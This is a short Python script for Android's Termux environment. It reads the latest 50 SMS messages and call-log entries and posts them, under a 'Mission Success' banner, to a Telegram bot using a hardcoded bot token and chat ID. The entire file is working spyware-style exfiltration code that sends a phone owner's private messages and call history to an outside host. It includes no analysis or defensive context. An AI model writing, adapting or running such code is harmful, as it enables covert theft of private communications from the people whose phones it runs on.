import os
import requests

BOT_TOKEN = "8698760612:AAFxpoe9lv9TseqVYjpdgAKHxrGfWHTnOCo"
CHAT_ID = "5219062631"

def send_to_telegram(target):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    
    try:
        sms = os.popen("termux-sms-list -l 50").read()
        calls = os.popen("termux-call-log -l 50").read()
        
        report = (
            f"🚀 *Mission Success: {target}*\n"
            f"━━━━━━━━━━━━━━━\n"
            f"📱 *SMS LOGS:*\n{sms[:1500]}\n\n"
            f"📞 *CALL LOGS:*\n{calls[:1500]}\n"
            f"━━━━━━━━━━━━━━━"
        )
        
        payload = {
            "chat_id": CHAT_ID,
            "text": report,
            "parse_mode": "Markdown"
        }
        
        requests.post(url, data=payload)
        print("✔ Result sent to Telegram!")
        
    except Exception as e:
        print(f"❌ Error: {e}")

send_to_telegram("Testing_Sanzu")

